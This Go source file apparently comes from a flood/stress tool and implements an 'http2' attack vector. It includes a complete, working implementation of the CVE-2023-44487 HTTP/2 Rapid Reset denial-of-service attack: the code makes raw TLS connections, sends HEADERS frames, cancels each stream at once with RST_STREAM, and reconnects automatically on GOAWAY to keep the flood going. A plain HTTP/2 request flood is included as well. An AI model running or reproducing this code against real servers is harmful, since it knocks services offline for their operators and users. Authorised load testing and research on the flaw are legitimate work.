package attack

import (
	"bytes"
	"context"
	"crypto/tls"
	"fmt"
	"net"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"

	"github.com/giuskywalkerxyz/squall/internal/engine"
)

// maxRapidStreamID is the largest valid client-initiated (odd) HTTP/2 stream
// identifier. Once a connection has used it, the next stream needs a fresh
// connection.
const maxRapidStreamID = uint32(1<<31 - 1)

// rapidReconnectDelay is the pause after a failed rapid-reset dial so workers
// do not spin hot against an unreachable target.
const rapidReconnectDelay = 100 * time.Millisecond

// http2Attacker is the "http2" vector. It has two modes on one name:
//
//   - normal (Config.RapidReset false): HTTP/2 over TLS negotiated via ALPN
//     through net/http with ForceAttemptHTTP2, sharing the floodHTTP worker
//     loop with http1.
//   - rapid reset (Config.RapidReset true): the CVE-2023-44487 pattern. Each
//     worker holds its own TLS connection with ALPN "h2" and speaks raw frames
//     through golang.org/x/net/http2.Framer: client preface, SETTINGS exchange,
//     then for every unit a HEADERS frame (END_HEADERS, no END_STREAM) on the
//     next odd stream ID immediately followed by RST_STREAM(CANCEL). The
//     server allocates stream state and tears it down before any body flows.
//     A reader goroutine per connection drains the server's frames (acking
//     SETTINGS and PING) and flags GOAWAY/EOF so the worker reconnects.
//
// Both modes require an https target URL.
type http2Attacker struct{}

func init() { Register("http2", func() Attacker { return http2Attacker{} }) }

// Run implements Attacker.
func (http2Attacker) Run(ctx context.Context, cfg Config, col *engine.Collector, lim *engine.Limiter) error {
	return runHTTP2(ctx, cfg, col, lim)
}

// runHTTP2 is shared by the http2 vector and the mixed vector.
func runHTTP2(ctx context.Context, cfg Config, col *engine.Collector, lim *engine.Limiter) error {
	u, err := validateTarget(cfg.Target)
	if err != nil {
		return err
	}
	if u.Scheme != "https" {
		return fmt.Errorf("target must be an https URL (got %q)", cfg.Target)
	}
	if cfg.RapidReset {
		return runRapidReset(ctx, cfg, u, col, lim)
	}

	rb, err := newRequestBuilder(cfg, u)
	if err != nil {
		return err
	}
	workers := effectiveWorkers(cfg)
	timeout := effectiveTimeout(cfg)

	tr := &http.Transport{
		Proxy: nil,
		DialContext: (&net.Dialer{
			Timeout:   timeout,
			KeepAlive: 30 * time.Second,
		}).DialContext,
		TLSClientConfig:     tlsConfigFor(u, cfg, []string{"h2", "http/1.1"}, tls.VersionTLS12),
		TLSHandshakeTimeout: timeout,
		DisableCompression:  true,
		MaxIdleConns:        workers * 2,
		MaxIdleConnsPerHost: workers,
		// Allows net/http to dial extra h2 connections when the server's
		// MAX_CONCURRENT_STREAMS is saturated.
		MaxConnsPerHost:   workers,
		IdleConnTimeout:   90 * time.Second,
		ForceAttemptHTTP2: true,
	}
	defer tr.CloseIdleConnections()

	return floodHTTP(ctx, cfg, rb, col, lim, func(_ int, req *http.Request) (*http.Response, error) {
		return tr.RoundTrip(req)
	})
}

// ---------------------------------------------------------------------------
// Rapid reset (CVE-2023-44487)
// ---------------------------------------------------------------------------

// runRapidReset drives cfg.Workers independent raw HTTP/2 connections, each
// opening streams with HEADERS and cancelling them immediately with
// RST_STREAM. One unit is one stream: col.AddSent(1, approxHeaderBytes) is
// recorded per HEADERS+RST_STREAM pair. The server answers resets with
// RST_STREAM/GOAWAY rather than responses, so this mode reports sent streams
// (and latency-free) rather than responses.
func runRapidReset(ctx context.Context, cfg Config, u *url.URL, col *engine.Collector, lim *engine.Limiter) error {
	rb, err := newRequestBuilder(cfg, u)
	if err != nil {
		return err
	}
	workers := effectiveWorkers(cfg)
	baseFields := rapidHeaderFields(cfg, rb)
	pathIdx := -1
	for i := range baseFields {
		if baseFields[i].Name == ":path" {
			pathIdx = i
			break
		}
	}

	var wg sync.WaitGroup
	wg.Add(workers)
	for w := 0; w < workers; w++ {
		go func() {
			defer wg.Done()
			fields := append([]hpack.HeaderField(nil), baseFields...)
			var rc *rapidConn
			var streamID uint32 = 1
			defer func() {
				if rc != nil {
					rc.close()
				}
			}()
			for {
				if ctx.Err() != nil {
					return
				}
				if rc == nil {
					var err error
					rc, err = dialRapidConn(ctx, u, cfg)
					if err != nil {
						if ctx.Err() != nil {
							return
						}
						col.AddError()
						if !sleepCtx(ctx, rapidReconnectDelay) {
							return
						}
						continue
					}
					streamID = 1
				}
				if err := lim.Wait(ctx); err != nil {
					return
				}
				// The reader flags the connection dead on GOAWAY or EOF;
				// recycle it instead of writing into a closing socket.
				if rc.dead.Load() || streamID > maxRapidStreamID {
					rc.close()
					rc = nil
					continue
				}
				fields[pathIdx].Value = rb.requestURI()
				n, err := rc.writeStream(streamID, fields)
				if err != nil {
					rc.close()
					rc = nil
					if ctx.Err() != nil {
						return
					}
					col.AddError()
					continue
				}
				streamID += 2
				col.AddSent(1, n)
			}
		}()
	}
	wg.Wait()
	return nil
}

// rapidHeaderFields builds the HPACK header list for one stream: the four
// HTTP/2 pseudo-headers plus user-agent and the operator's extra headers.
// Connection-specific headers are dropped (illegal in HTTP/2), "Host" is
// folded into :authority, and every name is lower-cased as HPACK requires.
// The :path value is a placeholder overwritten per stream.
func rapidHeaderFields(cfg Config, rb *requestBuilder) []hpack.HeaderField {
	fields := make([]hpack.HeaderField, 0, 5+len(rb.headers))
	fields = append(fields,
		hpack.HeaderField{Name: ":method", Value: rb.method},
		hpack.HeaderField{Name: ":scheme", Value: "https"},
		hpack.HeaderField{Name: ":authority", Value: rb.base.Host},
		hpack.HeaderField{Name: ":path", Value: "/"},
		hpack.HeaderField{Name: "user-agent", Value: rb.userAgent},
	)
	for _, hp := range rb.headers {
		name := strings.ToLower(hp.name)
		switch name {
		case "host":
			fields[2].Value = hp.value // :authority
		case "user-agent":
			fields[4].Value = hp.value
		case "connection", "keep-alive", "proxy-connection", "transfer-encoding", "upgrade":
			// Hop-by-hop headers are forbidden in HTTP/2.
		case "te":
			if !strings.EqualFold(hp.value, "trailers") {
				continue // only "te: trailers" is allowed in HTTP/2
			}
			fields = append(fields, hpack.HeaderField{Name: "te", Value: hp.value})
		default:
			fields = append(fields, hpack.HeaderField{Name: name, Value: hp.value})
		}
	}
	return fields
}

// rapidConn is one TLS connection dedicated to a single rapid-reset worker.
// The writer side (worker goroutine) and the reader side (readLoop goroutine)
// share the Framer: Framer reads and writes use separate buffers, and every
// write is additionally serialised by wmu.
type rapidConn struct {
	conn net.Conn
	fr   *http2.Framer

	// HPACK encoder state. An encoder is stateful (dynamic table), so the
	// encode + frame write pair must stay atomic and in order: wmu guards it.
	wmu  sync.Mutex
	enc  *hpack.Encoder
	hbuf bytes.Buffer

	dead      atomic.Bool // set by the reader when the connection is unusable
	done      chan struct{}
	closeOnce sync.Once
}

// dialRapidConn performs the TCP + TLS (ALPN h2) handshake, sends the HTTP/2
// client preface and an empty SETTINGS frame, waits for the server's SETTINGS
// and acknowledges it. The reader goroutine starts before dialRapidConn
// returns.
func dialRapidConn(ctx context.Context, u *url.URL, cfg Config) (*rapidConn, error) {
	timeout := effectiveTimeout(cfg)
	addr := u.Host
	if u.Port() == "" {
		addr = net.JoinHostPort(u.Hostname(), "443")
	}
	d := &net.Dialer{Timeout: timeout, KeepAlive: 30 * time.Second}
	raw, err := d.DialContext(ctx, "tcp", addr)
	if err != nil {
		return nil, err
	}
	tlsConf := &tls.Config{
		ServerName:         u.Hostname(),
		InsecureSkipVerify: cfg.Insecure, //nolint:gosec // --insecure is an explicit operator choice for lab/self-signed targets
		NextProtos:         []string{"h2"},
		MinVersion:         tls.VersionTLS12,
	}
	tc := tls.Client(raw, tlsConf)
	hctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	if err := tc.HandshakeContext(hctx); err != nil {
		raw.Close()
		return nil, err
	}
	if proto := tc.ConnectionState().NegotiatedProtocol; proto != "h2" {
		raw.Close()
		return nil, fmt.Errorf("server did not negotiate HTTP/2 via ALPN (got %q)", proto)
	}

	c := &rapidConn{conn: tc, fr: http2.NewFramer(tc, tc), done: make(chan struct{})}
	c.enc = hpack.NewEncoder(&c.hbuf)

	// Client connection preface: the magic string followed by a SETTINGS frame.
	c.wmu.Lock()
	_, err = tc.Write([]byte(http2.ClientPreface))
	if err == nil {
		err = c.fr.WriteSettings()
	}
	c.wmu.Unlock()
	if err != nil {
		raw.Close()
		return nil, err
	}

	// Wait for the server's SETTINGS before opening streams. The deadline
	// also bounds a server that accepts TLS but never speaks HTTP/2.
	_ = tc.SetReadDeadline(time.Now().Add(timeout))
	if err := c.readServerSettings(); err != nil {
		raw.Close()
		return nil, err
	}
	_ = tc.SetReadDeadline(time.Time{})

	go c.readLoop()
	return c, nil
}

// readServerSettings consumes frames until the server's initial SETTINGS
// arrives, acknowledges it and any PING seen along the way.
func (c *rapidConn) readServerSettings() error {
	for {
		f, err := c.fr.ReadFrame()
		if err != nil {
			return fmt.Errorf("reading server SETTINGS: %w", err)
		}
		switch fr := f.(type) {
		case *http2.SettingsFrame:
			if fr.IsAck() {
				continue
			}
			c.wmu.Lock()
			err = c.fr.WriteSettingsAck()
			c.wmu.Unlock()
			return err
		case *http2.PingFrame:
			if !fr.IsAck() {
				c.wmu.Lock()
				err = c.fr.WritePing(true, fr.Data)
				c.wmu.Unlock()
				if err != nil {
					return err
				}
			}
		case *http2.GoAwayFrame:
			return fmt.Errorf("server sent GOAWAY during handshake (code %v)", fr.ErrCode)
		}
	}
}

// readLoop drains server frames for the lifetime of the connection so the
// server's SETTINGS, PING, RST_STREAM and GOAWAY frames never pile up in the
// socket buffer. A GOAWAY or read error marks the connection dead; the worker
// notices on its next iteration and reconnects.
func (c *rapidConn) readLoop() {
	defer close(c.done)
	for {
		f, err := c.fr.ReadFrame()
		if err != nil {
			c.dead.Store(true)
			return
		}
		switch fr := f.(type) {
		case *http2.SettingsFrame:
			if fr.IsAck() {
				continue
			}
			c.wmu.Lock()
			err = c.fr.WriteSettingsAck()
			c.wmu.Unlock()
		case *http2.PingFrame:
			if fr.IsAck() {
				continue
			}
			c.wmu.Lock()
			err = c.fr.WritePing(true, fr.Data)
			c.wmu.Unlock()
		case *http2.GoAwayFrame:
			c.dead.Store(true)
			return
		}
		if err != nil {
			c.dead.Store(true)
			return
		}
	}
}

// writeStream HPACK-encodes fields and writes, as one atomic unit, a HEADERS
// frame (END_HEADERS set, END_STREAM clear) on streamID followed by
// RST_STREAM(CANCEL) on the same stream. It returns the approximate number of
// bytes written: the HEADERS frame header plus the encoded block, plus the
// 13-byte RST_STREAM frame.
func (c *rapidConn) writeStream(streamID uint32, fields []hpack.HeaderField) (int64, error) {
	c.wmu.Lock()
	defer c.wmu.Unlock()
	c.hbuf.Reset()
	for _, hf := range fields {
		if err := c.enc.WriteField(hf); err != nil {
			return 0, err
		}
	}
	block := c.hbuf.Bytes()
	err := c.fr.WriteHeaders(http2.HeadersFrameParam{
		StreamID:      streamID,
		BlockFragment: block,
		EndStream:     false,
		EndHeaders:    true,
	})
	if err == nil {
		err = c.fr.WriteRSTStream(streamID, http2.ErrCodeCancel)
	}
	if err != nil {
		return 0, err
	}
	return int64(9 + len(block) + 13), nil
}

// close shuts the socket down (unblocking the reader) and waits for readLoop
// to finish. It is safe to call on a connection that is already dead.
func (c *rapidConn) close() {
	c.closeOnce.Do(func() { _ = c.conn.Close() })
	<-c.done
}
